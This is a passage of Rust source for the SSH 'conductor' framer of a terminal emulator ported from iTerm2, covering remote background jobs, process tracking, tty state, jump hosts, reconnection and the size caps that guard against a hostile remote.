//! The framer half of the Conductor (`CR`, milestone 14c): iTerm2 splits
//! `Conductor+SSHCommandRunning.swift` from `Conductor.swift` the same way.

use crate::conductor::{encode_arguments, Command, Conductor, Context, Effect, Handler, RecoveryState, Setup, State};
use crate::flow_control::{Flow, FlowCommand, FlowOffReason, FramerFlowController, LedgerEvent, Parameters, RoundTrip, IT2_FLOW};
use crate::ssh_recovery::{flow_version_and_clock, Finished, RecoveryInfo};
use crate::conductor_parser::{AUTOPOLL_PID, NOTIF_PID};
use crate::framer_script::framer_code;
use crate::ssh_jumps::Reconnection;
use std::time::{Duration, Instant};

pub(crate) const FLOW_FLAG_LIMITED: i32 = 1;
const FLOW_FLAG_EXEMPT: i32 = 2;
const MAX_FLOW_ON_RETRIES: u8 = 3;
const MAX_FLOW_ROUND_TRIPS: usize = 512;
const MAX_PANE_IDS: usize = 1024;

/// The most autopoll text kept between EOF pieces (the parser's own cap for one block).
const AUTOPOLL_TEXT_MAX: usize = crate::conductor_parser::MAX_AUTOPOLL;
/// How many `%it2` frames a conductor keeps.
const IT2_INBOX_MAX: usize = 16;
/// The most of one `%it2` frame it keeps (F30).
pub(crate) const IT2_ENTRY_MAX: usize = 64 * 1024;

/// The most background jobs one conductor keeps; the remote answers each `run` with pid
/// lines, so a hostile one could add without end.
const MAX_JOBS: usize = 256;
/// The most output one job keeps (1 MiB, the parser's own cap on a block); the rest is dropped.
const JOB_OUTPUT_MAX: usize = 1024 * 1024;
/// The most output all of one conductor's jobs keep together (16 MiB); a hostile remote
/// could otherwise hold 256 jobs of 1 MiB, and more at each hook depth.
pub(crate) const JOBS_OUTPUT_MAX: usize = 16 * 1024 * 1024;
/// The most a login reply or a getenv value keeps (F13): a pid or a short failure text, a
/// PATH. More fails the login and drops the value.
pub const REPLY_MAX: usize = 16 * 1024;
/// The banner conductorQuit posts (`PS:25603-25612`); `identity` is the identity's
/// `description`. It lives here, with the effect that asks for it, because the pane applies it.
pub fn disconnected_banner(identity: &str) -> String {
    format!("Disconnected from {identity}")
}

/// The command whose output is the remote's host name (`CD:244`).
pub const DISCOVER_HOSTNAME: &str = "hostname -f";
/// The message when the remote's login answer is not a pid (this plan's; 14b has no such text).
pub fn invalid_pid(text: &str) -> String {
    format!("Invalid process ID from remote: {text}")
}

/// The longest uname, home directory or host name kept (a path's limit); a longer value is
/// treated as unusable.
const VALUE_MAX: usize = 4096;

/// The error a clock fetch gets when its connection goes before the reply.
const LOST: &str = "Failed to fetch time: the connection ended";

/// What a background command's result is for (`CR` completion closures), and the clock's
/// time offset: when its fetch began on the monotonic clock (`ssh_clock::monotonic`) and the
/// script call that asked, if any.
#[derive(Clone, Debug, PartialEq)]
pub enum Purpose {
    Uname,
    Home,
    Hostname,
    Ignore,
    TimeOffset { started: f64, token: Option<u64> },
    RemoteGitPython,
    RemoteGitState { key: String, generation: u64 },
    ClaudePy { op_id: u64 },
    ClaudeCmd { op_id: u64 },
}

/// A running background command (`handleBackgroundJob`): its output, channel 1 only. iTerm2
/// keeps the pieces and joins them with nothing at the end; Termurion appends each piece as it
/// comes, so the kept length is known at once (a remote streaming lone newlines sends a
/// piece per byte).
#[derive(Clone, Debug, PartialEq)]
pub struct Job {
    pub command: Command,
    pub purpose: Purpose,
    pub output: String,
}

/// The remote tty (`CD:672-679`).
#[derive(Clone, Copy, Debug, PartialEq)]
pub struct TtyState {
    pub echo: bool,
    pub icanon: bool,
}

impl Default for TtyState {
    fn default() -> Self {
        TtyState { echo: true, icanon: true }
    }
}

impl TtyState {
    /// Echo off with line input on.
    pub fn at_password_prompt(&self) -> bool {
        !self.echo && self.icanon
    }
}

impl Conductor {
    /// runRemoteCommand (`CR:57-69`): `run` on the framer; its reply is the child's pid, and
    /// the result reaches `complete` when the child ends. A framed pid of 0 answers at once.
    pub fn run_remote_command(&mut self, command: &str, purpose: Purpose) {
        if self.framed_pid == Some(0) {
            self.complete(&purpose, b"", -1);
            return;
        }
        self.send(Command::FramerRun(command.to_string()), Handler::RunRemote(purpose), false);
    }

    /// The pids of the running background commands.
    pub fn background_pids(&self) -> Vec<i32> {
        self.background_jobs.keys().copied().collect()
    }

    /// atPasswordPrompt (`CD:2700`).
    pub fn at_password_prompt(&self) -> bool {
        self.tty.at_password_prompt()
    }

    /// addBackgroundJob (`CR:51-55`) for a `run` reply line (`CD:2259-2271`): only an integer
    /// is a pid. The framer's own pseudo pids are never a job, nor the framed shell's pid (its
    /// terminate is the shell's `quit`, so the job would never complete), and at most
    /// `MAX_JOBS` run.
    pub(crate) fn add_background_job(&mut self, line: &str, command: Command, purpose: Purpose) {
        let Ok(pid) = line.parse::<i32>() else { return };
        if pid == AUTOPOLL_PID || pid == NOTIF_PID || Some(pid) == self.framed_pid {
            return;
        }
        if self.background_jobs.len() >= MAX_JOBS && !self.background_jobs.contains_key(&pid) {
            return;
        }
        if let Some(old) = self.background_jobs.insert(pid, Job { command, purpose, output: String::new() }) {
            self.job_output = self.job_output.saturating_sub(old.output.len());
        }
    }

    /// The completion closures of `exfiltrateUsefulFramerInfo`, the uname command and
    /// `handleGetHostname` (`CD:1912-1917`, `CD:1934-1940`, `CD:2205-2210`).
    fn complete(&mut self, purpose: &Purpose, data: &[u8], status: i32) {
        #[cfg(test)]
        self.completed.push((purpose.clone(), data.to_vec(), status));
        let text = String::from_utf8_lossy(data);
        match purpose {
            Purpose::Uname | Purpose::Home if status == 0 => {
                let value = Some(text.trim().to_string()).filter(|t| t.len() <= VALUE_MAX);
                if *purpose == Purpose::Uname {
                    self.uname = value;
                } else {
                    self.home_directory = value;
                }
                self.effects.push(Effect::StateChanged);
            }
            Purpose::Hostname if status == 0 && !text.is_empty() && text.trim().len() <= VALUE_MAX => {
                self.discovered_hostname = Some(text.trim().to_string());
            }
            Purpose::RemoteGitState { key, generation } => {
                if let Some((path, fetched)) = self.remote_git.finish(key, *generation, &text, status, self.now()) {
                    self.effects.push(Effect::RemoteGitDone {
                        guid: self.guid.clone(),
                        key: key.clone(),
                        path,
                        fetched,
                    });
                }
            }
            Purpose::ClaudeCmd { op_id } => {
                self.effects.push(Effect::ClaudeCmdDone {
                    guid: self.guid.clone(),
                    op_id: *op_id,
                    output: text.into_owned(),
                    status,
                });
            }
            _ => {}
        }
    }

    /// handleTTYNotif (`CD:2650-2679`): each word `-name` or `+name` (longer than one
    /// character) sets a flag; anything else is skipped. A repeated flag: the last one wins.
    fn handle_tty_notif(&mut self, message: &str) {
        for word in message.split(' ') {
            if word.chars().count() <= 1 {
                continue;
            }
            let enabled = match word.as_bytes()[0] {
                b'-' => false,
                b'+' => true,
                _ => continue,
            };
            match &word[1..] {
                "echo" => self.tty.echo = enabled,
                "icanon" => self.tty.icanon = enabled,
                _ => {}
            }
        }
    }

    /// handleNotif (`CD:2638-2648`): `%notif tty `, `%notif search `, and `%notif valve`.
    fn handle_notif(&mut self, message: &str) {
        if let Some(rest) = message.strip_prefix("%notif tty ") {
            self.handle_tty_notif(rest);
        } else if let Some(rest) = message.strip_prefix("%notif search ").filter(|r| crate::ssh_suggest::search_notif(r).is_some()) {
            // `CD:2681-2698`: the id and the file; a bad id or a payload past NOTIF_MAX never
            // queues (P18).
            self.effects.push(Effect::SearchNotif(rest.to_string()));
        } else if message.trim() == "%notif valve" {
            self.flow_valve_did_open();
        }
    }

    /// doFraming (`CD:1901-1930`), the framer path after python is found (`CD:2130-2161`).
    /// Every command is queued now and goes out after the previous one's reply. The `save`
    /// pairs go in a fixed order (iTerm2's dictionary order is arbitrary).
    pub fn frame(&mut self) {
        self.activate_pending_it2();
        self.exec_framer();
        self.start_flow_control_if_possible();
        let pairs = [
            ("dcsID", self.setup.dcs_id.clone()),
            ("sshargs", self.setup.sshargs.clone()),
            ("boolArgs", self.setup.bool_args.clone()),
            ("clientUniqueID", self.setup.client_unique_id.clone()),
        ];
        self.send(Command::FramerSave(pairs.into_iter().map(|(k, v)| (k.to_string(), v)).collect()), Handler::FireAndForget, false);
        if let Some(path) = self.it2_proxy.socket_path.clone() {
            self.send(Command::FramerIT2Listen(path), Handler::IT2Listen, false);
        }
        let uname = self.uname_command.clone();
        self.run_remote_command(&uname, Purpose::Uname);
        self.exfiltrate_useful_framer_info();
        if self.my_jump.is_some() {
            // framerJump (`CD:1970-1972`): the jump script replaces the login.
            let script = self.jump_script();
            self.send(Command::FramerEval(script), Handler::Jump(Vec::new()), false);
        } else {
            let cwd = self.setup.initial_directory.clone().unwrap_or_else(|| "$HOME".to_string());
            let launch_kind = crate::ssh_inject::remote_launch_kind(&self.setup.parsed.command_args);
            let cmd = crate::ssh_inject::remote_command_string(self.modified_command_args.as_deref(), &self.setup.parsed.command_args);
            let cmd = crate::ssh_inject::framer_login_command(
                cmd.as_deref(),
                self.put_it2_on_command_path && self.it2_proxy.nonce.is_some(),
                self.login_shell.as_deref(),
                &launch_kind,
            );
            let args = crate::ssh_inject::framer_login_args(
                self.modified_command_args.as_deref(),
                &self.setup.parsed.command_args,
                cmd.as_deref(),
            );
            self.send(Command::FramerLogin { cwd, args }, Handler::FramerLogin(Vec::new()), false);
        }
        if self.autopoll_enabled {
            self.send(Command::FramerAutopoll, Handler::FireAndForget, false);
        }
        // handleGetHostname: its pid line adds a Hostname job (`CD:2198-2214`).
        self.send(Command::FramerRun(DISCOVER_HOSTNAME.into()), Handler::RunRemote(Purpose::Hostname), false);
        self.effects.push(Effect::StateChanged);
    }

    fn activate_pending_it2(&mut self) {
        let put_on_shell_path = std::mem::take(&mut self.pending_it2_on_shell_path);
        let Some(home) = self.pending_it2_home.take() else {
            return;
        };
        if home.is_empty() {
            return;
        }
        let nonce = crate::conductor_it2::IT2ProxyState::random_hex(16);
        let sock = crate::conductor_it2::IT2ProxyState::socket_path_for_home(&home);
        let py_path = format!("{}/.iterm2/{}", home.trim_end_matches('/'), crate::ssh_inject::IT2_PY_FILENAME);
        self.it2_proxy.nonce = Some(nonce.clone());
        self.it2_proxy.socket_path = Some(sock.clone());
        self.it2_proxy.py_path = Some(py_path.clone());

        let mut vars = vec![
            ("IT2_NONCE", nonce),
            ("IT2_PY", py_path),
            ("IT2_SOCK", sock),
        ];
        if put_on_shell_path {
            vars.push(("IT2_PUT_BIN_ON_PATH", "1".to_string()));
        }
        vars.sort_by(|a, b| a.0.cmp(b.0));
        for (key, value) in vars {
            self.send(Command::Setenv { key: key.to_string(), value }, Handler::FailIfNonzero, false);
        }
    }

    /// exfiltrateUsefulFramerInfo (`CD:1932-1940`): the remote's home and PATH.
    fn exfiltrate_useful_framer_info(&mut self) {
        self.run_remote_command("echo $HOME", Purpose::Home);
        self.send(Command::FramerGetenv("PATH".into()), Handler::Getenv("PATH".into(), None), false);
    }

    /// jumpScript (`CD:1754-1770`, `2062`): the script for `my_jump`, which it uses up, passing
    /// `--no-shell-integration` when this hop was started without shell integration.
    fn jump_script(&mut self) -> String {
        let jump = self.my_jump.take();
        let raw = jump.as_ref().map_or("", |j| j.sshargs.as_str());
        crate::ssh_jumps::jump_script(crate::ssh_jumps::IT2SSH, raw, self.setup.inject)
    }

    /// jumpWithEval (`CD:1772-1774`): a host without a usable Python evals the script through
    /// conductor.sh, fire and forget.
    pub(crate) fn jump_with_eval(&mut self) {
        use base64::Engine;
        let script = self.jump_script();
        let code = base64::engine::general_purpose::STANDARD.encode(script.as_bytes());
        self.send(Command::Eval(code), Handler::FireAndForget, false);
    }

    /// childDidBeginJumping (`CD:1776-1778`): the next hop's conductor took this one's jumps.
    pub fn child_did_begin_jumping(&mut self) {
        self.my_jump = None;
    }

    /// reconnectionInfo (`CD:737-741`): the current directory wins over the initial one.
    pub fn reconnection_info(&self) -> Reconnection {
        Reconnection {
            sshargs: self.setup.sshargs.clone(),
            initial_directory: self.current_directory.clone().or_else(|| self.setup.initial_directory.clone()),
            boolargs: self.setup.bool_args.clone(),
        }
    }

    /// The hops from the outermost to this conductor (`PS:2956-2966`).
    pub fn sequence(&self) -> Vec<Reconnection> {
        let mut out = self.parent.as_ref().map(|p| p.sequence()).unwrap_or_default();
        out.push(self.reconnection_info());
        out
    }

    /// The hops a new session reconnects through (Duplicate Session, Duplicate Tab, a saved
    /// arrangement), or None for a plain session. Beyond iTerm2 (ruling, final review I1): only
    /// the hops from the outermost whose arguments it2ssh here bound (`arguments_are_bound`; a
    /// nested hook is text the host above printed, so in practice the first hop alone), and only
    /// through `ssh_jumps::safe_hops`, the one validator.
    pub fn reconnect_hops(&self) -> Option<Vec<Reconnection>> {
        let mut chain = Vec::new();
        let mut c = Some(self);
        while let Some(conductor) = c {
            chain.push(conductor);
            c = conductor.parent.as_deref();
        }
        let vouched: Vec<Reconnection> = chain.iter().rev().take_while(|c| c.setup.claim.arguments_are_bound()).map(|c| c.reconnection_info()).collect();
        crate::ssh_jumps::safe_hops(&vouched)
    }

    /// The first hop: the only one it2ssh here could have bound.
    pub fn outermost(&self) -> &Conductor {
        self.parent.as_deref().map_or(self, Conductor::outermost)
    }

    pub fn outermost_mut(&mut self) -> &mut Conductor {
        if self.parent.is_none() {
            return self;
        }
        self.parent.as_mut().expect("checked").outermost_mut()
    }

    /// Whether the chain's first hook was vouched for by Termurion's own origin token: it2ssh
    /// here started the session. Its ssh arguments may still be the host's, so this never
    /// decides what runs locally (that is `reconnect_hops` and `split_identity`).
    pub fn root_is_local(&self) -> bool {
        self.parent.as_ref().map_or(self.setup.claim.token_is_ours(), |p| p.root_is_local())
    }

    /// The host a split of this session connects to (`PS:2947-2952`), when it may go into a
    /// local command line. Always the outermost host (`profileForSplit`, iTerm2 254b69486): a
    /// nested hook is text the hop above printed and could name any user, port or host. Only
    /// when it2ssh here bound that hop's arguments (`arguments_are_bound`), and only a name
    /// `identity_is_safe` takes.
    pub fn split_identity(&self) -> Option<crate::ssh_args::Identity> {
        match &self.parent {
            Some(parent) => parent.split_identity(),
            None => self.setup.claim.arguments_are_bound().then(|| self.identity()).filter(crate::ssh_jumps::identity_is_safe),
        }
    }

    /// finalizeFraming (`CD:2398-2411`): the login's answer is the shell's pid, or why there is
    /// none. The pieces join with nothing (StringArray).
    pub(crate) fn finalize_framing(&mut self, status: u8, lines: &[String]) {
        let text = lines.concat();
        if status != 0 {
            self.fail(&text);
            return;
        }
        let Ok(pid) = text.parse::<i32>() else {
            self.fail(&invalid_pid(&text));
            return;
        };
        self.set_framed_pid(Some(pid));
        self.effects.push(Effect::SendInitialText);
        self.effects.push(Effect::StateChanged);
        self.effects.push(Effect::StopQueueingInput);
    }

    /// The framedPID setter (`CD:293-302`): a pid joins the connected hosts.
    pub(crate) fn set_framed_pid(&mut self, pid: Option<i32>) {
        self.framed_pid = pid;
        if pid.is_some() {
            self.effects.push(Effect::Registered { guid: self.guid.clone(), identity: self.identity() });
        }
    }

    /// Finds this conductor or an ancestor by its `guid`.
    pub fn find_by_guid(&self, guid: &str) -> Option<&Conductor> {
        if self.guid == guid {
            return Some(self);
        }
        self.parent.as_deref()?.find_by_guid(guid)
    }

    /// Finds this conductor or an ancestor mutably by its `guid`.
    pub fn find_by_guid_mut(&mut self, guid: &str) -> Option<&mut Conductor> {
        if self.guid == guid {
            return Some(self);
        }
        self.parent.as_deref_mut()?.find_by_guid_mut(guid)
    }

    /// Finds this conductor or an ancestor by its `guid`.
    /// What `getenv` learned about a remote variable.
    pub fn environment_variable(&self, name: &str) -> Option<&str> {
        self.environment_variables.get(name).map(String::as_str)
    }

    /// execFramer (`CD:2044-2063`): `runpython` with the framer as its program, written on
    /// success; the version is set at once, before any reply.
    pub(crate) fn exec_framer(&mut self) {
        let code = framer_code(self.depth());
        self.send(Command::RunPython(code.clone()), Handler::WriteOnSuccess(code), false);
        self.framer_version = Some(2);
    }

    /// quit, Shell > ssh > Disconnect: queued and in-flight work is canceled, then the reader is
    /// told to quit. A framer gets its own `quit` (`ad80b196b`); conductor.sh gets the pre-framer
    /// one, unless it has ended or was restored without a framer (`e0f077e36`).
    pub fn quit(&mut self) {
        let can_send_quit = self.can_quit();
        self.has_ended = true;
        self.teardown_it2(true);
        self.flow_may_be_on = false;
        self.flow_pending_retry = None;
        self.stop_flow_control();
        self.cancel_all();
        if self.framing() {
            self.quit_framer();
        } else if can_send_quit {
            self.send(Command::Quit, Handler::FireAndForget, false);
        }
        self.effects.push(Effect::Deregistered { guid: self.guid.clone() });
        self.effects.push(Effect::Quit);
        self.effects.push(Effect::StateChanged);
    }

    /// The framer's `quit`, once in this conductor's life (stricter than iTerm2): the framer goes at
    /// the first, and a second would be read by the shell before it. A recovered or restored
    /// framer has a new conductor.
    fn quit_framer(&mut self) {
        if !self.framer_quit_sent && !self.has_command(&|c| *c == Command::FramerQuit) {
            self.send(Command::FramerQuit, Handler::FireAndForget, false);
        }
    }

    /// Tells `conductor.sh` to exit cleanly when hook parameters could not be understood
    /// (`e6e13ee0b`): writes the line prefix and pre-framer `quit` without starting setup.
    pub fn quit_without_starting(&mut self) {
        self.has_ended = true;
        self.flow_may_be_on = false;
        if !self.line_prefix.is_empty() {
            let prefix = self.line_prefix.clone();
            self.write(&prefix);
        }
        self.send(Command::Quit, Handler::FireAndForget, false);
        self.effects.push(Effect::Deregistered { guid: self.guid.clone() });
        self.effects.push(Effect::StateChanged);
    }

    pub(crate) fn teardown_it2(&mut self, fail_closed_prompt: bool) {
        let actions = self.it2_demux.cancel_all();
        for action in actions {
            if let crate::conductor_it2::DemuxAction::Cancel(connid) = action {
                self.effects.push(Effect::It2Cancel { guid: self.guid.clone(), connid });
            }
        }
        let waiters = std::mem::take(&mut self.it2_waiters);
        for req in waiters {
            self.effects.push(Effect::It2Cancel { guid: self.guid.clone(), connid: req.connid });
        }
        if fail_closed_prompt && self.it2_proxy.auth_pending {
            self.it2_proxy.auth_pending = false;
            self.effects.push(Effect::It2DismissPrompt { guid: self.guid.clone() });
        }
    }

    pub fn it2_display_name(&self) -> String {
        let raw = format!("ssh {}", self.identity().compact(&crate::ssh_args::local_user()));
        crate::inert_files::shown_name(&raw)
    }

    pub fn it2_proxy_active(&self) -> bool {
        self.framing() && self.it2_proxy.nonce.is_some() && self.it2_proxy.listen_succeeded
    }

    pub fn it2_authorized_by_user(&self) -> bool {
        self.it2_proxy.authorized == Some(true)
    }

    pub fn it2_client_record_json(&self) -> Option<String> {
        self.it2_proxy.client_record_json()
    }

    pub fn adopt_it2_recovery_state(&mut self, other: &mut Conductor) {
        self.it2_proxy = other.it2_proxy.clone();
        self.it2_proxy.auth_pending = false;
        other.teardown_it2(true);
    }

    pub fn it2_send_stdout(&mut self, connid: &str, text: &str) {
        if let Some(action) = self.it2_demux.emit_raw(connid, crate::conductor_it2::FRAME_STDOUT, text.as_bytes()) {
            self.apply_it2_demux_action(action);
        }
    }

    pub fn it2_send_stderr(&mut self, connid: &str, text: &str) {
        if let Some(action) = self.it2_demux.emit_raw(connid, crate::conductor_it2::FRAME_STDERR, text.as_bytes()) {
            self.apply_it2_demux_action(action);
        }
    }

    pub fn it2_finish(&mut self, connid: &str, code: i32) {
        for action in self.it2_demux.finish(connid, code) {
            self.apply_it2_demux_action(action);
        }
    }

    pub fn mint_host_grant(&mut self, host: &str, granted_at: f64, replacing: Option<&str>) {
        let token = crate::it2_host_grants::IT2GrantToken::mint();
        let Ok(py) = token.remote_write_statements(replacing) else {
            return;
        };
        let grant = token.into_grant(host, granted_at);
        self.send(Command::FramerExecPythonStatements(py), Handler::It2GrantWrite(grant), false);
    }

    fn apply_it2_demux_action(&mut self, action: crate::conductor_it2::DemuxAction) {
        match action {
            crate::conductor_it2::DemuxAction::Send { connid, frame } => {
                self.send(Command::FramerIT2Send { connid, data: frame }, Handler::FireAndForget, false);
            }
            crate::conductor_it2::DemuxAction::Close(connid) => {
                self.send(Command::FramerIT2Close(connid), Handler::FireAndForget, false);
            }
            crate::conductor_it2::DemuxAction::Cancel(connid) => {
                self.effects.push(Effect::It2Cancel { guid: self.guid.clone(), connid });
            }
            crate::conductor_it2::DemuxAction::StartRun(req) => {
                self.effects.push(Effect::It2StartRun {
                    guid: self.guid.clone(),
                    client_unique_id: self.setup.client_unique_id.clone(),
                    display_name: self.it2_display_name(),
                    req,
                });
            }
        }
    }

    /// handleTerminate (`CD:2544-2575`): a process of a deeper conductor is the parent's. The
    /// framed shell ending sends the framer's `quit`, so it and then ssh exit (`ad80b196b`; fire
    /// and forget; once, a remote that repeats the terminate queues no more); a job completes
    /// with its output and `rc`.
    pub fn handle_terminate(&mut self, pid: i32, rc: i32, depth: i32) {
        if depth != self.depth() {
            self.via_parent(|parent| parent.handle_terminate(pid, rc, depth));
            return;
        }
        if Some(pid) == self.framed_pid {
            self.has_ended = true;
            self.flow_may_be_on = false;
            self.stop_flow_control();
            self.cancel_enqueued(&|c| *c != Command::FramerQuit);
            self.quit_framer();
        } else {
            self.flow_pane_did_end(pid);
            self.unregister_tracked_pid(pid);
            if self.framer_panes.remove(&pid) {
                self.effects.push(Effect::FramerPaneExited {
                    guid: self.guid.clone(),
                    pid,
                    rc,
                });
            }
            if let Some(job) = self.background_jobs.remove(&pid) {
                self.job_output = self.job_output.saturating_sub(job.output.len());
                self.complete(&job.purpose, job.output.as_bytes(), rc);
            }
        }
    }

    /// handleSideChannelOutput (`CD:2582-2636`): routed by depth like the rest. The autopoll
    /// pid feeds the process list; the notif pid is the tty rule; a job keeps channel 1 and any other
    /// channel completes it at once with -2 (it stays and completes again at its end).
    pub fn handle_side(&mut self, text: &str, pid: i32, channel: i32, depth: i32) {
        if depth != self.depth() {
            self.via_parent(|parent| parent.handle_side(text, pid, channel, depth));
            return;
        }
        if pid == AUTOPOLL_PID {
            // "EOF" hands the text to the process list and re-arms the poll; any other piece
            // joins the text (`CD:2600-2611`), up to the cap. Termurion-side guard: the poll is
            // re-armed only when none is queued or in flight (iTerm2 adds one per EOF, so a
            // remote that never ends the command grows the queue until the timeout).
            if text == "EOF" {
                let polled = std::mem::take(&mut self.autopoll);
                let changed = self.processes().is_some_and(|p| p.handle(&polled));
                if !self.has_command(&|c| *c == Command::FramerAutopoll) {
                    self.send(Command::FramerAutopoll, Handler::FireAndForget, false);
                }
                if changed {
                    self.effects.push(Effect::ProcessesChanged);
                }
            } else {
                let mut end = text.len().min(AUTOPOLL_TEXT_MAX.saturating_sub(self.autopoll.len()));
                while !text.is_char_boundary(end) {
                    end -= 1;
                }
                self.autopoll.push_str(&text[..end]);
            }
            return;
        }
        if pid == NOTIF_PID {
            self.handle_notif(text);
        }
        let left = JOBS_OUTPUT_MAX.saturating_sub(self.job_output);
        let Some(job) = self.background_jobs.get_mut(&pid) else { return };
        if channel == 1 {
            let room = JOB_OUTPUT_MAX.saturating_sub(job.output.len()).min(left);
            let mut end = text.len().min(room);
            while !text.is_char_boundary(end) {
                end -= 1;
            }
            // Grow by doubling but never past the job's cap, so its allocation stays within
            // what the cap counts.
            let len = job.output.len();
            if job.output.capacity() - len < end {
                job.output.reserve_exact((len + end).next_power_of_two().min(JOB_OUTPUT_MAX) - len);
            }
            job.output.push_str(&text[..end]);
            self.job_output += end;
        } else {
            let purpose = job.purpose.clone();
            self.complete(&purpose, b"", -2);
        }
    }

    /// handleIT2 (`CD:2593-2600`): routes `%it2` frames to the owning depth, keeps the bounded
    /// inbox snapshot, accounts flow-v2 bytes, and drives `ConductorIT2Demux`.
    pub fn handle_it2(&mut self, text: &str, depth: i32) {
        if self.abandoned {
            return;
        }
        if depth != self.depth() {
            self.via_parent(|parent| parent.handle_it2(text, depth));
            return;
        }
        let mut end = text.len().min(IT2_ENTRY_MAX);
        while !text.is_char_boundary(end) {
            end -= 1;
        }
        self.it2_inbox.push(text[..end].to_string());
        if self.it2_inbox.len() > IT2_INBOX_MAX {
            self.it2_inbox.remove(0);
        }
        if self.flow_version >= 2 {
            let mut parts = text.split(' ');
            if let (Some(_), Some("data"), Some(b64), Some(_), Some(_), None) =
                (parts.next(), parts.next(), parts.next(), parts.next(), parts.next(), parts.next())
                && b64.len() % 4 == 0
            {
                let padding = if b64.ends_with("==") { 2 } else if b64.ends_with('=') { 1 } else { 0 };
                let bytes = (b64.len() / 4).saturating_mul(3).saturating_sub(padding);
                self.flow_it2_did_consume(bytes);
            }
        }
        let nonce = self.it2_proxy.nonce.clone();
        let actions = self.it2_demux.handle(text, nonce.as_deref());
        for action in actions {
            self.apply_it2_demux_action(action);
        }
    }

    /// The remote process list (`CD:461-470`): made at first use once the shell is framed,
    /// it registers the framed pid with the framer (fire and forget) and tracks it. None
    /// while not framing.
    pub fn processes(&mut self) -> Option<&mut crate::ssh_procs::Provider> {
        // None until a recovered conductor has resynchronized (`CD:721`).
        if self.waiting_to_resync {
            return None;
        }
        let pid = self.framed_pid?;
        if self.procs.is_none() {
            let mut provider = crate::ssh_procs::Provider::new(pid);
            provider.track(pid);
            self.procs = Some(provider);
            self.send(Command::FramerRegister(pid), Handler::FireAndForget, false);
        }
        self.procs.as_mut()
    }

    /// transitiveProcesses (`CD:684-694`): the names of this conductor's shell's descendants
    /// then its parent's, as the remotes spell them. A conductor that is not framing has
    /// none, and a list that has not arrived gives none (never an error).
    pub fn transitive_process_names(&self) -> Vec<String> {
        let Some(pid) = self.framed_pid else { return Vec::new() };
        let mut names = self.procs.as_ref().map(|p| p.descendant_names(pid)).unwrap_or_default();
        if let Some(parent) = &self.parent {
            names.extend(parent.transitive_process_names());
        }
        names
    }

    /// Registers every tracked pid with framer again (`reregisterTrackedPIDs`): a framer reset
    /// drops process registrations, and the tracked set includes remote pane pids alongside the
    /// login shell.
    pub fn reregister_tracked_pids(&mut self, extra: Option<i32>) {
        let mut pids: Vec<i32> = self.procs.as_mut().map(|p| p.tracked()).unwrap_or_default();
        if let Some(pid) = extra {
            if let Some(p) = self.procs.as_mut() {
                p.track(pid);
            }
            if !pids.contains(&pid) {
                pids.push(pid);
            }
        }
        for pid in pids {
            self.send(Command::FramerRegister(pid), Handler::FireAndForget, false);
        }
    }

    /// Registers an additional pid (e.g. a remote tmux or framer pane pid) on this framing
    /// conductor if not already tracked.
    pub fn register_tracked_pid(&mut self, pid: i32) {
        if let Some(procs) = self.processes() {
            if procs.tracked().contains(&pid) {
                return;
            }
            procs.track(pid);
            self.send(Command::FramerRegister(pid), Handler::FireAndForget, false);
        }
    }

    /// Unregisters a tracked pid when its remote pane ends. Only sends `deregister` if `pid`
    /// was actually registered as tracked.
    pub fn unregister_tracked_pid(&mut self, pid: i32) {
        let was_tracked = self.procs.as_mut().is_some_and(|p| {
            let had = p.tracked().contains(&pid);
            p.untrack(pid);
            had
        });
        if was_tracked && self.framing() {
            self.send(Command::FramerDeregister(pid), Handler::FireAndForget, false);
        }
    }

    /// The job and its ancestors on this conductor's remote for a specific tracked `pid`.
    pub fn remote_job_for(&self, pid: i32) -> Option<(Option<crate::proctree::Job>, Vec<String>)> {
        let provider = self.procs.as_ref().filter(|p| !p.rows().is_empty())?;
        Some(provider.job(pid))
    }

    /// The job and its ancestors on this conductor's remote, once a process list has arrived.
    pub fn remote_job(&self) -> Option<(Option<crate::proctree::Job>, Vec<String>)> {
        self.remote_job_for(self.framed_pid?)
    }

    /// Once a second, for every framing conductor in the chain (parents first): make its
    /// process list if it has none and publish its CPU value. True when a value was pushed.
    pub fn tick_processes(&mut self) -> bool {
        let mut pushed = self.parent.as_mut().is_some_and(|p| p.tick_processes());
        if self.framed_pid.is_some() {
            pushed |= self.processes().is_some_and(|p| p.tick());
        }
        pushed
    }

    /// Whether this conductor or a parent frames (has a process list to publish).
    pub fn frames_anywhere(&self) -> bool {
        self.framing() || self.parent.as_ref().is_some_and(|p| p.frames_anywhere())
    }

    /// The depths where this conductor or a parent has a framer a recovery may ask, bit n for
    /// depth n up to the hooks' cap: it frames, or a recovery there is under way and may start
    /// over (`hasFramingConductorAtDepth`, iTerm2 254b69486).
    pub fn recoverable_depths(&self) -> u16 {
        let own = (self.framing() || matches!(self.state(), State::Recovery(_))) && (0..=crate::ssh_hook::MAX_DEPTH).contains(&self.depth());
        let own = if own { 1 << self.depth() } else { 0 };
        own | self.parent.as_ref().map_or(0, |p| p.recoverable_depths())
    }

    /// The innermost conductor that frames: a session shows its remote's values, and while its
    /// newest hop is still setting up, the hop under it.
    pub fn innermost_framing(&self) -> Option<&Conductor> {
        if self.framing() { Some(self) } else { self.parent.as_deref().and_then(Conductor::innermost_framing) }
    }

    /// fetchTimeOffset (`CD:619-649`): the clock script through the framer's `runpy`. Its
    /// answer is an `Effect::TimeOffset` carrying `token`, when a script call asked.
    /// `started` is the fetch's time on the monotonic clock, `local_now` the wall clock the
    /// script subtracts.
    pub fn fetch_time_offset(&mut self, local_now: f64, started: f64, token: Option<u64>) {
        let script = crate::ssh_clock::script(local_now);
        self.send(Command::FramerExecPythonStatements(script), Handler::Ephemeral(Purpose::TimeOffset { started, token }, Vec::new()), false);
    }

    /// The reply of an ephemeral command: the time offset's is parsed with its round trip.
    pub(crate) fn finish_ephemeral(&mut self, purpose: &Purpose, lines: &[String], status: u8) {
        match purpose {
            Purpose::TimeOffset { started, token } => {
                let latency = crate::ssh_clock::monotonic(self.now()) - started;
                let result = crate::ssh_clock::parse_reply(status == 0, &lines.concat(), latency);
                self.effects.push(Effect::TimeOffset { token: *token, result });
            }
            Purpose::RemoteGitPython => {
                let py = (status == 0).then(|| lines.concat());
                let now = self.now();
                let (runs, failed_paths) = self.remote_git.finish_python_lookup(py, now);
                for run in runs {
                    self.run_remote_command(&run.command_line, Purpose::RemoteGitState { key: run.key, generation: run.generation });
                }
                for path in failed_paths {
                    let key = crate::git_state::cache_key(&path, None, false);
                    self.effects.push(Effect::RemoteGitDone {
                        guid: self.guid.clone(),
                        key,
                        path,
                        fetched: crate::git_state::Fetched::default(),
                    });
                }
            }
            Purpose::ClaudePy { op_id } => {
                self.effects.push(Effect::ClaudePyDone {
